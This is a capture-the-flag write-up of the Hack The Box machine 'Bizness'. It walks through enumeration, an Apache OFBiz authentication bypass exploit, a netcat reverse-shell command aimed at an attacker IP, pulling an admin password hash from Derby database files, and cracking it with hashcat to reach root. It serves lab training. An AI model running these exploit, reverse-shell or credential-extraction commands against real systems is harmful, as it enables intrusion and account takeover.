


# Hack The Box – Bizness Write-Up
![](images/1.png)
## Machine Overview

- **Platform:** Hack The Box
- **Machine:** Bizness
- **Difficulty:** Easy
- **Operating System:** Linux
- **Initial Access:** Apache OFBiz authentication bypass / RCE
- **Privilege Escalation:** Extracting and cracking an OFBiz administrator password hash

Bizness is an easy Linux machine that demonstrates how a vulnerability in Apache OFBiz can provide unauthenticated remote code execution. After obtaining an initial shell, we investigate the application's Derby database and recover a stored password hash. Converting the hash into a format supported by Hashcat allows us to crack the password and gain root access.

---

## 1. Reconnaissance and Enumeration

### Initial Port Scan

First, we define the target and attacker IP addresses as environment variables. This makes the commands easier to reuse without repeatedly entering IP addresses.

**Attacker machine – Parrot OS:**

```bash
iamwhoiam㉿stp369:~$ export TARGET_IP='<TARGET_IP>'
iamwhoiam㉿stp369:~$ export ATTACKER_IP='<ATTACKER_VPN_IP>'
```

We begin with a full TCP port scan to identify the services running on the target.

```bash
iamwhoiam㉿stp369:~$ sudo nmap -p- -n -Pn --disable-arp-ping -sS -sV -sC -vvv -T5 $TARGET_IP -oN bizness.nmap
```

The scan identifies three open ports:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.4p1 |
| 80/tcp | HTTP | nginx 1.18.0 |
| 443/tcp | HTTPS | nginx 1.18.0 |

The HTTP service redirects requests to the hostname `bizness.htb`. We therefore add the hostname to the local hosts file.

```bash
iamwhoiam㉿stp369:~$ echo "$TARGET_IP bizness.htb" | sudo tee -a /etc/hosts
```

### Web Enumeration

Next, we access the website through the browser and discover that the application is hosted behind nginx.

We use FFUF to identify additional directories and endpoints:

```bash
iamwhoiam㉿stp369:~$ ffuf -u https://bizness.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -fc 302 --recursion --recursion-depth 2
```

The scan identifies interesting paths, including:

- `/control`
- `/accounting`

Visiting these endpoints reveals an Apache OFBiz login interface.

This identifies Apache OFBiz as the application we should investigate further.

---

## 2. Initial Access – Apache OFBiz RCE

During vulnerability research, we identify an authentication bypass vulnerability affecting Apache OFBiz.

The original exploit chain uses **CVE-2023-51467**, which can be leveraged to achieve remote code execution without valid application credentials.

We prepare a Netcat listener on the attacker machine to receive the reverse shell.

**Attacker machine:**

```bash
iamwhoiam㉿stp369:~$ nc -lvnp 5000
```

Next, we download the publicly available exploit repository:

```bash
iamwhoiam㉿stp369:~$ git clone https://github.com/jakabakos/Apache-OFBiz-Authentication-Bypass.git
iamwhoiam㉿stp369:~$ cd Apache-OFBiz-Authentication-Bypass
```

We execute the exploit against the target and provide a reverse-shell command.

```bash
iamwhoiam㉿stp369:~/Apache-OFBiz-Authentication-Bypass$ python3 exploit.py --url https://bizness.htb --cmd "nc -e /bin/bash $ATTACKER_IP 5000"
```

If the exploit succeeds, the target connects back to our Netcat listener.

We receive a shell running under the `ofbiz` account.

**Target machine – initial shell:**

```bash
ofbiz@bizness:~$ whoami
ofbiz
```

We verify the current user's home directory and locate the user flag:

```bash
ofbiz@bizness:~$ cat ~/user.txt
```

<text>**User flag:** Redacted</text>

---

## 3. Privilege Escalation – Extracting Database Credentials

After obtaining access as `ofbiz`, we begin examining the application's files and configuration.

Apache OFBiz uses an Apache Derby database. Its database files are stored in:

```text
/opt/ofbiz/runtime/data/derby/ofbiz/seg0
```

We navigate to the database directory:

```bash
ofbiz@bizness:~$ cd /opt/ofbiz/runtime/data/derby/ofbiz/seg0
```

Since Derby stores database information in binary files, we use `strings` to search for readable text.

The following command checks the database files for references to the OFBiz account:

```bash
ofbiz@bizness:/opt/ofbiz/runtime/data/derby/ofbiz/seg0$ find . -type f -exec sh -c 'if strings "$1" 2>/dev/null | grep -q "ofbiz"; then echo "$1"; fi' _ {} \; | sort
```

Among the results, we identify a potentially interesting database file named `c54d0.dat`.

We inspect its readable contents:

```bash
ofbiz@bizness:/opt/ofbiz/runtime/data/derby/ofbiz/seg0$ strings c54d0.dat | grep admin
```

The output reveals an administrator account and its stored password hash:

```text
userLoginId="admin"
currentPassword="$SHA$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I"
```

### Understanding the Password Hash

The stored password uses a SHA-based format with URL-safe Base64 encoding.

Before attempting to crack it, we convert the encoded value into standard Base64 and decode it.

The conversion is performed from the attacker machine:

```bash
iamwhoiam㉿stp369:~$ echo "uP0_QaVBpDWFeo8-dRzDqRwXQ2I" | tr '_-' '/+' | base64 -d | xxd -p
```

The resulting hash is:

```text
b8fd3f41a541a435857a8f3e751cc3a91c174362
```

We also identify the salt value, `d`, from the original database entry.

### Cracking the Hash with Hashcat

We use Hashcat with mode `120`, which supports SHA-1 with a salt appended to the hash.

```bash
iamwhoiam㉿stp369:~$ hashcat -m 120 -a 0 "b8fd3f41a541a435857a8f3e751cc3a91c174362:d" /usr/share/wordlists/rockyou.txt
```

After processing the wordlist, Hashcat recovers the password.

| Account | Recovered password |
|---|---|
| root | `monkeybizness` |

---

## 4. Root Access

With the recovered password, we attempt to switch from the `ofbiz` account to root.

**Target machine:**

```bash
ofbiz@bizness:~$ su root
Password: monkeybizness
```

The password is accepted, giving us a root shell.

We verify our privileges:

```bash
root@bizness:~# whoami
root
```

Finally, we read the root flag:

```bash
root@bizness:~# cat /root/root.txt
```

<text>**Root flag:** Redacted</text>

---
![](images/2.png)

## 5. Attack Path Summary

1. Performed Nmap scanning and identified SSH, HTTP, and HTTPS.
2. Added `bizness.htb` to `/etc/hosts`.
3. Used FFUF to discover `/control` and `/accounting`.
4. Identified the Apache OFBiz application.
5. Exploited the OFBiz authentication bypass vulnerability to obtain remote code execution.
6. Received a reverse shell as the `ofbiz` user.
7. Examined the Derby database files and discovered the administrator password hash.
8. Converted the URL-safe Base64 value into a crackable SHA-1 hash format.
9. Used Hashcat and the RockYou wordlist to recover the password.
10. Switched to root and retrieved the root flag.

## 6. Key Learning Points

- **Nmap:** Identifying exposed ports and running services.
- **FFUF:** Discovering hidden web directories and application endpoints.
- **Apache OFBiz:** Understanding the security impact of authentication bypass vulnerabilities.
- **Reverse Shells:** Establishing interactive access from a compromised service.
- **Apache Derby:** Locating and examining application database files.
- **Base64 Encoding:** Understanding the difference between standard and URL-safe Base64.
- **Hashcat:** Identifying hash formats and performing password recovery.
- **Linux Privilege Escalation:** Reusing recovered credentials to obtain administrative access.

## Conclusion

The Bizness machine demonstrates how a vulnerable web application can become the starting point for a complete system compromise. The initial foothold comes from an Apache OFBiz vulnerability, while the privilege escalation path relies on examining the application's Derby database and recovering a stored password.

The most important lesson is that sensitive credentials stored in application databases can expose the entire system, especially when passwords are reused between application and operating-system accounts.

